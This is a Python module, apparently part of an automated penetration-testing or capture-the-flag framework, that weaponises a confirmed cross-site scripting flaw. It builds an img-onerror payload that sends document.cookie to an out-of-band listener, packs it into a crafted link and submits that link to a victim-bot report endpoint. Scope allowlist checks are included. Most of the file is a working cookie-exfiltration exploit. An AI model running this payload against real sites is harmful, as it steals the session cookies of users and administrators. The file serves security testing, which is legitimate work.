from __future__ import annotations

import secrets
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse
from typing import Any

import requests

from sage.core import xss_chain
from sage.execution.probes.base import ProbeContext, declined, register


@register("xss_exfil_probe")
def run(ctx: ProbeContext, step: dict, request_cfg: dict[str, Any]) -> dict:
    """Weaponize a confirmed XSS: submit a cookie-exfiltrating payload URL to a victim-bot
    endpoint and let the bot's browser beacon its secret cookie (often the flag) back to
    our OOB collaborator. SAGE only submits the request; the *bot* runs the JS.

    params: ``vuln_url`` (the XSS page), ``param`` (the XSS parameter), ``report_url``
    (bot-trigger endpoint), ``report_param`` (default ``url``), ``report_method``
    (default ``POST``). ``oob_base_url`` is injected per-step by the executor.
    """
    base_url = str(step.get("oob_base_url", "") or "").rstrip("/")
    if not base_url:
        return declined("xss_exfil_probe", "no collaborator listener",
                        stdout="xss_exfil skipped: no collaborator listener")

    vuln_url = str(request_cfg.get("vuln_url", "") or "")
    param = str(request_cfg.get("param", "") or "")
    report_url = str(request_cfg.get("report_url", "") or "")
    report_param = str(request_cfg.get("report_param", "url") or "url")
    report_method = str(request_cfg.get("report_method", "POST")).upper()
    timeout = int(step.get("timeout_sec", 60))
    allowlist = ctx.scope_allowlist(step)
    if vuln_url and param and not report_url and request_cfg.get("auto_discover_report_form"):
        known = [form for forms in ctx.known_forms.values() for form in forms]
        discovered = xss_chain.build_xss_exfil_params(vuln_url, param, known)
        if discovered:
            report_url = str(discovered["report_url"])
            report_param = str(discovered["report_param"])
            report_method = str(discovered["report_method"])
    if not (vuln_url and param and report_url):
        return {"observations": [], "stdout": "xss_exfil skipped: need vuln_url, param, report_url", "stderr": "", "exit_code": 0, "runner": "builtin"}

    denial = ctx.scope_denial(report_url, allowlist) or ctx.scope_denial(vuln_url, allowlist)
    if denial is not None:
        return denial

    token = secrets.token_hex(8)
    callback = f"{base_url}/exfil/{token}"
    # The exfil payload: on execution in the bot, beacon document.cookie to our listener.
    exfil_payload = f"<img src=x onerror=\"new Image().src='{callback}?c='+encodeURIComponent(document.cookie)\">"
    parsed = urlparse(vuln_url)
    query = [(k, v) for k, v in parse_qsl(parsed.query, keep_blank_values=True) if k != param]
    query.append((param, exfil_payload))
    malicious_url = urlunparse(parsed._replace(query=urlencode(query)))

    session = ctx.session(report_url)
    params: dict[str, Any] = {}
    data: Any = None
    if report_method == "GET":
        params = {report_param: malicious_url}
    else:
        data = {report_param: malicious_url}
    try:
        _, denial = ctx.request_with_scope(
            session, method=report_method, url=report_url, params=params, data=data,
            json_body=None, headers={}, timeout=timeout, allow_redirects=True, allowlist=allowlist,
        )
    except (requests.Timeout, requests.RequestException) as exc:
        return {"observations": [], "stdout": f"xss_exfil submit failed: {exc}", "stderr": str(exc), "exit_code": 1, "runner": "builtin"}
    if denial is not None and "stderr" in denial:
        return denial

    # Record the probe token; the orchestrator correlates the bot's callback (and extracts
    # the exfiltrated cookie/flag) at finalize.
    observation = {
        "type": "oob_probe",
        "value": f"xss_exfil:{param}",
        "token": token,
        "family": "xss_exfil",
        "param": param,
        "callback_url": callback,
    }
    return {
        "observations": [observation],
        "stdout": f"xss_exfil submitted to {report_url} ({report_param}) token={token} via {param}",
        "stderr": "",
        "exit_code": 0,
        "runner": "builtin",
    }
